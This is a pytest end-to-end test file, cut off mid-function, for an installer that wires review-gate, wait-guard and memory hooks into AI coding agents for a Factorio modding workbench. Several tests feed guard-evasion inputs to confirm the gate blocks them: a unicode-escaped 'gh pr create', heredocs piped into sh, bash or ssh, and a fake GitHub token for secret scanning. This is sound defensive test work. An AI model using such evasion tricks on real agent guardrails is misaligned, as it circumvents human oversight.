"""End-to-end tests for factorio-travel-setup in isolated temp HOME directories."""
from __future__ import annotations

import importlib.machinery
import importlib.util
import json
import os
import stat
import subprocess
import sys
from pathlib import Path

NL = chr(10)
EM_DASH = chr(0x2014)
REPO = Path(__file__).resolve().parent.parent


def _env(tmp_path: Path, extra: dict | None = None) -> dict:
    env = dict(os.environ)
    env["HOME"] = str(tmp_path)
    env["XDG_DATA_HOME"] = str(tmp_path / ".local" / "share")
    env["PATH"] = f"{tmp_path / '.local' / 'bin'}:{env.get('PATH', '')}"
    for k in (
        "XDG_CONFIG_HOME", "XDG_CACHE_HOME",
        "FACTORIO_WB_CONFIG", "FACTORIO_WB_STATE", "FACTORIO_WB_MEMORY_DIR", "WB_ALLOW_UNTAGGED_MEMORIES",
        "GEMINI_CLI", "GEMINI_CLI_HOME", "VAULT_DIR",
        "CLAUDE_CODE_DISABLE_AUTO_MEMORY", "CODEX_DISABLE_AUTO_MEMORY", "GEMINI_CLI_DISABLE_AUTO_MEMORY",
        "WB_HEADLESS", "CLAUDECODE", "CLAUDE_CODE_ENTRYPOINT",
        "CODEX_HOME", "CODEX_THREAD_ID", "CODEX_SESSION_ID", "CODEX_SANDBOX", "CODEX_CI",
    ):
        env.pop(k, None)
    if extra:
        env.update(extra)
    return env


AGY_STUB = NL.join([
    "#!/usr/bin/env python3",
    "import json, os, sys",
    "args = sys.argv[1:]",
    "log = os.environ.get('AGY_STUB_LOG')",
    "if log:",
    "    tmp = f'{log}.{os.getpid()}.tmp'",
    "    open(tmp, 'w').write(json.dumps(args))",
    "    os.replace(tmp, log)",
    "line = sys.stdin.readline()",
    "evt = json.loads(line)",
    "assert evt['event'] == 'user' and evt['message']['content'], evt",
    "status = os.environ.get('AGY_STUB_STATUS', 'SUCCESS')",
    "print(json.dumps({'event': 'init', 'conversation_id': 'c1', 'init': {}}))",
    "print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': status,",
    "    'response': 'Verdict: OK' + chr(10) if status == 'SUCCESS' else '', 'error': '' if status == 'SUCCESS' else 'quota exceeded'}}))",
    "",
])


def _stub(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    path.chmod(path.stat().st_mode | stat.S_IXUSR)


def _load_script(name: str, path: Path):
    loader = importlib.machinery.SourceFileLoader(name, str(path))
    spec = importlib.util.spec_from_loader(name, loader)
    assert spec is not None
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


def test_shell_scripts_syntax():
    bash_scripts = [
        REPO / "bootstrap-ubuntu.sh",
        REPO / "install.sh",
        REPO / "bin" / "factorio-fetch-headless",
        REPO / "bin" / "blender-gpu-check",
        REPO / "bin" / "orca-install-ubuntu",
        REPO / "bin" / "lab",
        REPO / "hooks" / "daily-log-stop.sh",
    ]
    for s in bash_scripts:
        r = subprocess.run(["bash", "-n", str(s)], capture_output=True, text=True)
        assert r.returncode == 0, f"bash -n failed for {s}: {r.stderr}"

    # Guard against accidental stripped line-continuation backslashes on apt-get install
    bs = (REPO / "bootstrap-ubuntu.sh").read_text(encoding="utf-8")
    for ln in bs.splitlines():
        assert not ln.strip().endswith("apt-get install -y -qq"), f"empty apt-get install line: {ln}"

    sh_scripts = [
        REPO / "hooks" / "review-gate.sh",
        REPO / "hooks" / "wait-guard.sh",
        REPO / "hooks" / "helper-hint.sh",
    ]
    for s in sh_scripts:
        r = subprocess.run(["sh", "-n", str(s)], capture_output=True, text=True)
        assert r.returncode == 0, f"sh -n failed for {s}: {r.stderr}"


def test_all_python_files_compile():
    import py_compile
    for p in sorted(REPO.rglob("*")):
        if not p.is_file() or any(x in p.parts for x in (".git", "__pycache__", ".pytest_cache")):
            continue
        if p.suffix == ".py" or (p.parent.name in ("bin", "hooks") and p.read_bytes().startswith(b"#!/usr/bin/env python3")):
            py_compile.compile(str(p), doraise=True)


def test_install_check_uninstall_preserves_user_config_and_upgrades_hooks(tmp_path: Path):
    env = _env(tmp_path)
    (tmp_path / ".claude").mkdir()
    (tmp_path / ".claude" / "CLAUDE.md").write_text("# My personal notes" + NL, encoding="utf-8")
    hooks_dir = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks"
    # Simulate a legacy install with .py hook entries alongside user's own hook
    (tmp_path / ".claude" / "settings.json").write_text(
        json.dumps({
            "customKey": True,
            "hooks": {
                "PreToolUse": [
                    {"matcher": "Edit", "hooks": [{"type": "command", "command": "echo hi"}]},
                    {"matcher": "Bash", "hooks": [{"type": "command", "command": str(hooks_dir / "review-gate.py")}]},
                ]
            },
        }),
        encoding="utf-8",
    )
    iso_codex = tmp_path / "iso-codex"
    iso_codex.mkdir(parents=True)
    (iso_codex / "AGENTS.md").write_text("# Codex user notes" + NL, encoding="utf-8")
    (iso_codex / "hooks.json").write_text(
        json.dumps({
            "hooks": {
                "PreToolUse": [
                    {"matcher": "apply_patch", "hooks": [{"type": "command", "command": "echo user-codex"}]},
                ]
            },
        }),
        encoding="utf-8",
    )
    env["CODEX_HOME"] = str(iso_codex)
    agy_cfg = tmp_path / ".gemini" / "config"
    agy_cfg.mkdir(parents=True)
    (agy_cfg / "hooks.json").write_text(
        json.dumps({"my-lint": {"PostToolUse": [{"matcher": "write_file", "hooks": [{"command": "echo lint"}]}]}}),
        encoding="utf-8",
    )
    (tmp_path / ".gemini" / "GEMINI.md").write_text("# Agy user notes" + NL, encoding="utf-8")

    r = subprocess.run(
        [str(REPO / "install.sh"), "--harnesses", "antigravity,codex,claude"], env=env, capture_output=True, text=True,
    )
    assert r.returncode == 0, r.stdout + r.stderr
    assert "/hooks" in r.stdout

    # Antigravity: rules block in ~/.gemini/GEMINI.md, named hooks in ~/.gemini/config/hooks.json, user hook kept
    assert "<!-- factorio-workbench: begin -->" in (tmp_path / ".gemini" / "GEMINI.md").read_text(encoding="utf-8")
    a_inst = json.loads((agy_cfg / "hooks.json").read_text(encoding="utf-8"))
    assert "my-lint" in a_inst
    rg = a_inst["factorio-workbench-review-gate"]["PreToolUse"][0]
    assert rg["matcher"] == "run_command"
    assert rg["hooks"][0]["command"] == f"WB_HOOK_ADAPTER=antigravity {hooks_dir / 'review-gate.sh'}"
    assert a_inst["factorio-workbench-daily-log"]["Stop"][0]["command"].endswith("daily-log-stop.sh")
    assert a_inst["factorio-workbench-memory-prompt"]["PreInvocation"][0]["type"] == "command"

    assert (tmp_path / ".local" / "bin" / "cross-review").is_file()
    assert (tmp_path / ".local" / "bin" / "vault-log").is_file()
    assert (tmp_path / ".local" / "bin" / "vault-sync").is_file()
    assert (tmp_path / ".local" / "bin" / "wb-status").is_file()
    assert (tmp_path / ".local" / "bin" / "orca-install-ubuntu").is_file()
    assert (tmp_path / ".local" / "bin" / "wt").is_file()
    assert (tmp_path / ".claude" / "skills" / "factorio-2-1-dev" / "SKILL.md").is_file()
    assert (tmp_path / ".claude" / "skills" / "voice-refresh" / "SKILL.md").is_file()
    assert (tmp_path / ".agents" / "skills" / "cross-review" / "SKILL.md").is_file()
    assert (tmp_path / ".agents" / "skills" / "voice-refresh" / "SKILL.md").is_file()
    assert (tmp_path / "vault" / "Open Threads.md").is_file()
    assert (tmp_path / "vault" / "Projects" / "Voice Profile.md").is_file()

    # Legacy .py hook replaced with fast-path .sh wrapper in Claude
    s_inst = json.loads((tmp_path / ".claude" / "settings.json").read_text(encoding="utf-8"))
    pre_cmds = [h["command"] for g in s_inst["hooks"]["PreToolUse"] for h in g["hooks"]]
    assert str(hooks_dir / "review-gate.sh") in pre_cmds
    assert str(hooks_dir / "review-gate.py") not in pre_cmds
    assert str(hooks_dir / "wait-guard.sh") in pre_cmds
    assert str(hooks_dir / "helper-hint.sh") in pre_cmds

    # Codex AGENTS.md block and hooks.json entries installed alongside user's hook
    assert "<!-- factorio-workbench: begin -->" in (iso_codex / "AGENTS.md").read_text(encoding="utf-8")
    c_inst = json.loads((iso_codex / "hooks.json").read_text(encoding="utf-8"))
    c_pre = [h["command"] for g in c_inst["hooks"]["PreToolUse"] for h in g["hooks"]]
    assert f"WB_HOOK_ADAPTER=codex {hooks_dir / 'review-gate.sh'}" in c_pre
    assert f"WB_HOOK_ADAPTER=codex {hooks_dir / 'wait-guard.sh'}" in c_pre
    assert f"WB_HOOK_ADAPTER=codex {hooks_dir / 'helper-hint.sh'}" in c_pre
    assert "echo user-codex" in c_pre
    assert any(
        h["command"] == str(hooks_dir / "daily-log-stop.sh")
        for g in c_inst["hooks"]["Stop"] for h in g["hooks"]
    )

    rc = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc.returncode == 0, rc.stdout + rc.stderr
    assert "[OK  ] codex-config" in rc.stdout
    assert "[OK  ] antigravity-config" in rc.stdout
    assert "[OK  ] cross-review" in rc.stdout

    # AGENTS.override.md produces a warning in check
    (iso_codex / "AGENTS.override.md").write_text("# override" + NL, encoding="utf-8")
    rc_ov = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[WARN] codex-override" in rc_ov.stdout
    (iso_codex / "AGENTS.override.md").unlink()

    ru = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert ru.returncode == 0, ru.stdout + ru.stderr
    assert not (tmp_path / ".local" / "bin" / "cross-review").exists()
    assert (tmp_path / "vault" / "Projects" / "Voice Profile.md").is_file()
    assert (tmp_path / ".claude" / "CLAUDE.md").read_text(encoding="utf-8").strip() == "# My personal notes"
    assert (iso_codex / "AGENTS.md").read_text(encoding="utf-8").strip() == "# Codex user notes"
    assert (tmp_path / ".gemini" / "GEMINI.md").read_text(encoding="utf-8").strip() == "# Agy user notes"
    assert list(json.loads((agy_cfg / "hooks.json").read_text(encoding="utf-8"))) == ["my-lint"]
    s = json.loads((tmp_path / ".claude" / "settings.json").read_text(encoding="utf-8"))
    assert s["customKey"] is True
    assert len(s["hooks"]["PreToolUse"]) == 1
    cs = json.loads((iso_codex / "hooks.json").read_text(encoding="utf-8"))
    assert len(cs["hooks"]["PreToolUse"]) == 1
    assert cs["hooks"]["PreToolUse"][0]["hooks"][0]["command"] == "echo user-codex"
    assert "Stop" not in cs["hooks"]
    assert (tmp_path / "vault" / "Open Threads.md").is_file()


def test_vault_log_recall_and_offline_sync(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)

    vault = tmp_path / "vault"
    bare = tmp_path / "vault-remote.git"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(bare)], check=True)
    subprocess.run(["git", "-C", str(vault), "init", "-q", "-b", "main"], check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.email", "t@example.com"], check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.name", "T"], check=True)
    subprocess.run(["git", "-C", str(vault), "remote", "add", "origin", str(bare)], check=True)
    subprocess.run(["git", "-C", str(vault), "add", "-A"], check=True)
    subprocess.run(["git", "-C", str(vault), "commit", "-q", "-m", "seed"], check=True)
    subprocess.run(["git", "-C", str(vault), "push", "-q", "-u", "origin", "main"], check=True)

    proj = vault / "Projects" / "First Bloom.md"
    proj.write_text(
        NL.join([
            "# First Bloom",
            "",
            "**Status (2026-12-10):** Act 1 spike green.",
            "",
            "## Next session (start here) (2026-12-10)",
            "",
            "- Build reef growth tests",
            "",
        ]),
        encoding="utf-8",
    )
    (vault / "Open Threads.md").write_text(
        NL.join([
            "# Open Threads",
            "",
            "## factorio",
            "- [ ] Calibrate First Bloom shadow alpha ([[2026-12-15]])",
            "",
        ]),
        encoding="utf-8",
    )

    bad = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "vault-log"), "First Bloom", "factorio"],
        input=f"- bad {EM_DASH} dash" + NL, env=env, capture_output=True, text=True,
    )
    assert bad.returncode == 2

    ok = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "vault-log"), "First Bloom", "factorio [[First Bloom]]"],
        input="- Added reef growth unit test" + NL, env=env, capture_output=True, text=True,
    )
    assert ok.returncode == 0, ok.stderr

    rec = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "vault-recall"), "First Bloom"],
        env=env, capture_output=True, text=True,
    )
    assert rec.returncode == 0, rec.stderr
    assert "Act 1 spike green" in rec.stdout
    assert "Added reef growth unit test" in rec.stdout
    assert "Calibrate First Bloom shadow alpha" in rec.stdout

    # Offline commit (--no-push), then later sync pushes even though working tree is now clean
    vs = str(tmp_path / ".local" / "bin" / "vault-sync")
    r_off = subprocess.run([vs, "--no-push"], env=env, capture_output=True, text=True)
    assert r_off.returncode == 0, r_off.stderr
    assert "committed" in r_off.stdout

    r_on = subprocess.run([vs], env=env, capture_output=True, text=True)
    assert r_on.returncode == 0, r_on.stderr
    assert "pushed" in r_on.stdout

    # Remote now has the commit
    rem_log = subprocess.run(["git", "-C", str(bare), "log", "--oneline"], capture_output=True, text=True)
    assert "vault backup" in rem_log.stdout


def test_memory_inject_claude_and_gemini(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    mem_dir = tmp_path / "mem"
    mem_dir.mkdir()
    env["FACTORIO_WB_MEMORY_DIR"] = str(mem_dir)
    env["WB_ALLOW_UNTAGGED_MEMORIES"] = "1"
    hook = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "memory-inject.py")

    # Empty memory dir should fast-exit without creating sqlite cache
    p0 = json.dumps({"hook_event_name": "UserPromptSubmit", "session_id": "s0", "prompt": "configure blender gpu"})
    r0 = subprocess.run([hook], input=p0, env=env, capture_output=True, text=True)
    assert r0.returncode == 0 and r0.stdout == ""
    assert not (tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "memory-inject" / "fts-cache.sqlite").exists()

    (mem_dir / "feedback_blender_gpu.md").write_text(
        NL.join([
            "---",
            "name: Blender GPU fallback",
            "description: Never hardcode METAL on Ubuntu",
            "type: feedback",
            "metadata:",
            r'  triggers: "blender\s+-b"',
            "---",
            "Use OPTIX/CUDA/HIP with CPU fallback on Ubuntu.",
            "",
        ]),
        encoding="utf-8",
    )

    p1 = json.dumps({"hook_event_name": "UserPromptSubmit", "session_id": "s1", "prompt": "configure blender gpu cycles on ubuntu"})
    r1 = subprocess.run([hook], input=p1, env=env, capture_output=True, text=True)
    assert r1.returncode == 0
    out1 = json.loads(r1.stdout)
    assert "OPTIX/CUDA/HIP" in out1["hookSpecificOutput"]["additionalContext"]

    r2 = subprocess.run([hook], input=p1, env=env, capture_output=True, text=True)
    assert r2.stdout == ""

    g_env = dict(env, WB_HOOK_ADAPTER="gemini")
    p3 = json.dumps({
        "hook_event_name": "AfterTool",
        "session_id": "s2",
        "tool_name": "run_shell_command",
        "tool_input": {"command": "blender -b -P sprite.py"},
    })
    r3 = subprocess.run([hook], input=p3, env=g_env, capture_output=True, text=True)
    assert r3.returncode == 0
    assert "OPTIX/CUDA/HIP" in json.loads(r3.stdout)["hookSpecificOutput"]["additionalContext"]


def test_wait_guard_heredocs_and_fastpath_wrappers(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    hooks = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks"
    wg = str(hooks / "wait-guard.sh")
    hh = str(hooks / "helper-hint.sh")

    # Fast-path bypass on plain command
    fast = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "git status"}}),
        env=env, capture_output=True, text=True,
    )
    assert fast.returncode == 0 and fast.stdout == ""

    # Blocks foreground sleep >= 20s
    r = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "sleep 30"}}),
        env=env, capture_output=True, text=True,
    )
    assert json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    # Allows sleep/while inside data-only heredoc (writing a script file, even with .sh/.lua extension)
    heredoc_cmd = "cat <<'EOF' > script.sh" + NL + "while true; do sleep 30; done" + NL + "EOF"
    hd = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": heredoc_cmd}}),
        env=env, capture_output=True, text=True,
    )
    assert hd.returncode == 0 and hd.stdout == ""

    # Still DENIES executed heredocs (`bash <<EOF`, `ssh host <<EOF`, and `cat <<EOF | sh`)
    for exec_cmd in (
        "bash <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "ssh box <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "cat <<'EOF' | sh" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "tee >(bash) <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "cat > >(sh) <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
    ):
        hx = subprocess.run(
            [wg],
            input=json.dumps({"tool_name": "Bash", "tool_input": {"command": exec_cmd}}),
            env=env, capture_output=True, text=True,
        )
        assert json.loads(hx.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny", exec_cmd

    # Allows `while read` over finite input
    wread = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "while IFS= read -r line; do echo $line; done < file.txt"}}),
        env=env, capture_output=True, text=True,
    )
    assert wread.returncode == 0 and wread.stdout == ""

    # Gemini exit 2 block
    rg = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "run_shell_command", "tool_input": {"command": "while true; do sleep 2; done"}}),
        env=dict(env, WB_HOOK_ADAPTER="gemini"), capture_output=True, text=True,
    )
    assert rg.returncode == 2
    assert "wait-for" in rg.stderr

    # Helper hint fast-path + expanded factorio flags
    h1 = subprocess.run(
        [hh],
        input=json.dumps({"session_id": "hs1", "tool_name": "Bash", "tool_input": {"command": "factorio --scenario2map mod/s1"}}),
        env=env, capture_output=True, text=True,
    )
    assert "factorio-run" in json.loads(h1.stdout)["hookSpecificOutput"]["additionalContext"]
    h2 = subprocess.run(
        [hh],
        input=json.dumps({"session_id": "hs2", "tool_name": "Bash", "tool_input": {"command": "factorio-run factorio --test-scenario mod/s1"}}),
        env=env, capture_output=True, text=True,
    )
    assert h2.stdout == ""


def test_cross_review_routing_secrets_auto_diff_and_gate(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    cr = str(tmp_path / ".local" / "bin" / "cross-review")
    rg = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "review-gate.sh")

    sample = tmp_path / "design.md"
    sample.write_text("# Design" + NL + "Build headless runner." + NL, encoding="utf-8")

    # Fast-path allows plain git command
    plain = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": "git status"}}),
        env=env, capture_output=True, text=True,
    )
    assert plain.returncode == 0 and plain.stdout == ""

    # Blocks gh pr create (including unicode-escaped payload)
    blocked = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": "gh pr create --title test"}}),
        env=env, capture_output=True, text=True,
    )
    assert json.loads(blocked.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    escaped_payload = r'{"session_id":"rev1","tool_name":"Bash","tool_input":{"command":"\u0067h pr create --title x"}}'
    assert "\\u0067" in escaped_payload
    blocked_esc = subprocess.run([rg], input=escaped_payload, env=env, capture_output=True, text=True)
    assert json.loads(blocked_esc.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    skipped = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": 'REVIEW_SKIP="one-line fix" gh pr create --title test'}}),
        env=env, capture_output=True, text=True,
    )
    assert skipped.stdout == ""

    sec = tmp_path / "bad.txt"
    sec.write_text("token = ghp_" + "A" * 30 + NL, encoding="utf-8")
    rsec = subprocess.run([cr, "--kind", "doc", "--goal", "x", "--file", str(sec), "--dry-run"], env=env, capture_output=True, text=True)
    assert rsec.returncode == 3

    # Test --diff auto + Factorio binary exclusion
    repo = tmp_path / "code" / "mod"
    repo.mkdir(parents=True)
    subprocess.run(["git", "-C", str(repo), "init", "-q", "-b", "main"], check=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.email", "t@example.com"], check=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.name", "T"], check=True)
    (repo / "control.lua").write_text("local x = 1" + NL, encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "."], check=True)
    subprocess.run(["git", "-C", str(repo), "commit", "-q", "-m", "init"], check=True)
    (repo / "control.lua").write_text("local x = 2" + NL, encoding="utf-8")
    (repo / "sprite.blend").write_bytes(b"BLENDER_BINARY_DATA")
    rd_auto = subprocess.run(
        [cr, "--kind", "code", "--goal", "test auto", "--repo", str(repo), "--diff", "auto", "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert rd_auto.returncode == 0, rd_auto.stderr
    assert "reviewer=codex" in rd_auto.stdout

    # Default pairing antigravity + codex: Codex sessions get Antigravity, everything else gets Codex
    rd_from_codex = subprocess.run(
        [cr, "--kind", "doc", "--goal", "test", "--file", str(sample), "--dry-run"],
        env=dict(env, CODEX_THREAD_ID="thread-1"), capture_output=True, text=True,
    )
    assert rd_from_codex.returncode == 0 and "reviewer=antigravity" in rd_from_codex.stdout
    rd_from_gemini = subprocess.run(
        [cr, "--kind", "doc", "--goal", "test", "--file", str(sample), "--dry-run"],
        env=dict(env, GEMINI_CLI="1"), capture_output=True, text=True,
    )
    assert rd_from_gemini.returncode == 0 and "reviewer=codex" in rd_from_gemini.stdout
    # pick_reviewer falls back across configured harnesses
    cr_pick = _load_script("cross_review_pick", REPO / "bin" / "cross-review")
    assert cr_pick.pick_reviewer(None, {"CODEX_THREAD_ID": "t"}, {"harnesses": ["claude", "codex"]}) == "claude"
    assert cr_pick.pick_reviewer(None, {}, {"harnesses": ["antigravity", "codex"]}) == "codex"
    assert cr_pick.pick_reviewer(None, {"CLAUDECODE": "1"}, {"harnesses": ["claude", "codex"]}) == "codex"
    assert cr_pick.pick_reviewer("gemini", {}, {"harnesses": ["antigravity", "codex"]}) == "gemini"

    # Test nesting/session env stripping and sandbox flags in reviewer_command
    cr_mod = _load_script("cross_review_mod", REPO / "bin" / "cross-review")
    stub_x = tmp_path / ".local" / "bin" / "codex"
    stub_x.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'Verdict: OK'" + NL, encoding="utf-8")
    stub_x.chmod(stub_x.stat().st_mode | stat.S_IXUSR)
    stub_g = tmp_path / ".local" / "bin" / "gemini"
    stub_g.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'Verdict: OK'" + NL, encoding="utf-8")
    stub_g.chmod(stub_g.stat().st_mode | stat.S_IXUSR)
    stub_c = tmp_path / ".local" / "bin" / "claude"
    stub_c.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'Verdict: OK'" + NL, encoding="utf-8")
    stub_c.chmod(stub_c.stat().st_mode | stat.S_IXUSR)
    _stub(tmp_path / ".local" / "bin" / "agy", AGY_STUB)

    os.environ["CLAUDECODE"] = "1"
    os.environ["CODEX_THREAD_ID"] = "thread-nested"
    try:
        old_path = os.environ["PATH"]
        os.environ["PATH"] = env["PATH"]
        try:
            cmd_c, env_c = cr_mod.reviewer_command("claude", None)
            assert "CLAUDECODE" not in env_c
            assert "CODEX_THREAD_ID" not in env_c
            assert env_c["WB_HEADLESS"] == "1"
            assert "--disable-slash-commands" in cmd_c
            assert "--strict-mcp-config" in cmd_c
            assert cmd_c[cmd_c.index("--setting-sources") + 1] == ""
            cmd_x, env_x = cr_mod.reviewer_command("codex", "o4-mini")
            assert env_x["CODEX_DISABLE_AUTO_MEMORY"] == "1"
            assert "CODEX_THREAD_ID" not in env_x
            assert cmd_x[1] == "exec"
            assert cmd_x[cmd_x.index("--sandbox") + 1] == "read-only"
            assert "--ephemeral" in cmd_x
            assert "--skip-git-repo-check" in cmd_x
            assert "--ignore-user-config" in cmd_x
            assert "--ignore-rules" in cmd_x
            assert "features.shell_tool=false" in cmd_x
            assert "features.unified_exec=false" in cmd_x
            assert cmd_x[cmd_x.index("-m") + 1] == "o4-mini"
            assert cmd_x[-1] == "-"
            cmd_g, _ = cr_mod.reviewer_command("gemini", None)
            assert cmd_g[cmd_g.index("--approval-mode") + 1] == "plan"
            assert cmd_g[cmd_g.index("-e") + 1] == "none" and "--skip-trust" in cmd_g
        finally:
            os.environ["PATH"] = old_path
    finally:
        os.environ.pop("CLAUDECODE", None)
        os.environ.pop("CODEX_THREAD_ID", None)

    rrun = subprocess.run(
        [cr, "--kind", "plan", "--goal", "check", "--file", str(sample)],
        env=dict(env, CLAUDE_SESSION_ID="rev1"), capture_output=True, text=True,
    )
    assert rrun.returncode == 0, rrun.stderr
    assert "Verdict: OK" in rrun.stdout
    last_md = tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "cross-review" / "last-review.md"
    assert last_md.is_file() and "Verdict: OK" in last_md.read_text(encoding="utf-8")

    unblocked = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": "gh issue create --title test"}}),
        env=env, capture_output=True, text=True,
    )
    assert unblocked.stdout == ""
    other = subprocess.run(
        [rg], input=json.dumps({"session_id": "rev2", "tool_name": "Bash",
                               "tool_input": {"command": "gh " + "issue create"}}),
        env=env, capture_output=True, text=True,
    )
    assert "deny" in other.stdout

    pane_env = dict(env, GEMINI_SESSION_ID="inherited", ORCA_PANE_KEY="pane-A", WB_HOOK_ADAPTER="antigravity")
    subprocess.run([cr, "--kind", "plan", "--goal", "check", "--file", str(sample)],
                   env=pane_env, capture_output=True, check=True)
    payload = json.dumps({"hookEventName": "PreToolUse", "conversationId": "conv",
                          "toolCall": {"name": "run_command", "args": {"CommandLine": "gh " + "issue create"}}})
    for pane, allowed in [("pane-A", True), ("pane-B", False)]:
        gate = subprocess.run([rg], input=payload, env=dict(pane_env, ORCA_PANE_KEY=pane),
                              capture_output=True, text=True, check=True)
        assert (gate.stdout == "") if allowed else json.loads(gate.stdout)["decision"] == "deny"


def test_factorio_run_lua_check_traceback_and_timeout(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    frun = tmp_path / ".local" / "bin" / "factorio-run"

    mod_dir = tmp_path / "my-mod"
    mod_dir.mkdir()
    (mod_dir / "control.lua").write_text(
        NL.join([
            "-- comment mentioning global.foo and os.time should be ignored",
            "--[[ multiline comment with os.time() and io.open() ]]",
            "local msg = \"string mentioning os.time() and \\\"escaped\\\" -- global.bar\"",
            "local long_str = [[os.clock() inside long string]]",
            "local function on_tick()",
            "  global.count = (global.count or 0) + 1",
            "  local r = math.random()",
            "  return r",
            "end",
            "",
        ]),
        encoding="utf-8",
    )
    r_chk = subprocess.run([str(frun), "lua-check", str(mod_dir)], env=env, capture_output=True, text=True)
    assert r_chk.returncode == 0, r_chk.stdout + r_chk.stderr
    assert "2.x-storage" in r_chk.stdout
    assert "sandbox" not in r_chk.stdout
    assert "comment mentioning" not in r_chk.stdout

    # Bare `global` (1.x init idiom, pairs(global)) is flagged; fields and table keys are not
    fr_chk = _load_script("factorio_run_chk", REPO / "bin" / "factorio-run")
    for code in ("global = global or {}", "if not global then", "for k, v in pairs(global) do", "local g = global"):
        assert fr_chk._uses_global(code), code
    for code in ("local t = { global = true }", "x.global = 1", "obj:global()", "local globals = 1", "t = {a=1, global = 2}"):
        assert not fr_chk._uses_global(code), code

    # Sandbox-forbidden os.time / math.randomseed must fail with exit 1
    (mod_dir / "bad.lua").write_text("local t = os.time()" + NL + "math.randomseed(1)" + NL, encoding="utf-8")
    r_bad = subprocess.run([str(frun), "lua-check", str(mod_dir / "bad.lua")], env=env, capture_output=True, text=True)
    assert r_bad.returncode == 1
    assert "ERROR [sandbox]" in r_bad.stdout

    # Test filter_lines preserves Lua stack tracebacks after Error line
    fr_mod = _load_script("factorio_run_mod", REPO / "bin" / "factorio-run")
    sample_log = [
        "   0.123 Info ModManager.cpp:100: Loading mod foo",
        "   1.234 Error MainLoop.cpp:1429: Exception at tick 12: The mod First Bloom caused a non-recoverable error.",
        "Error while running event first-bloom::on_tick (ID 0)",
        "__first-bloom__/control.lua:42: attempt to index field 'reef' (a nil value)",
        "stack traceback:",
        "    __first-bloom__/control.lua:42: in function 'tick_reef'",
        "    __first-bloom__/control.lua:88: in function <__first-bloom__/control.lua:80>",
        "   1.500 Info ServerMultiplayerManager.cpp:900: Goodbye",
    ]
    kept = fr_mod.filter_lines(sample_log, fr_mod.KEEP_FACTORIO, fr_mod.ERROR_START_FACTORIO, is_factorio=True)
    joined = NL.join(kept)
    assert "__first-bloom__/control.lua:42" in joined
    assert "tick_reef" in joined
    assert "Loading mod foo" not in joined
    assert "Goodbye" not in joined

    # Test timeout kills hung process cleanly
    fake_fac = tmp_path / ".local" / "bin" / "factorio"
    fake_fac.write_text("#!/bin/sh" + NL + "sleep 30" + NL, encoding="utf-8")
    fake_fac.chmod(fake_fac.stat().st_mode | stat.S_IXUSR)
    rt = subprocess.run(
        [str(frun), "factorio", "--timeout", "1"],
        env=dict(env, FACTORIO_BIN=str(fake_fac)),
        capture_output=True, text=True,
    )
    assert rt.returncode == 124
    assert "timeout=true" in rt.stdout


def test_wt_worktree_lifecycle_and_wb_status(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    wt = str(tmp_path / ".local" / "bin" / "wt")

    repo = tmp_path / "code" / "demo-mod"
    repo.mkdir(parents=True)
    subprocess.run(["git", "-C", str(repo), "init", "-q", "-b", "main"], check=True)
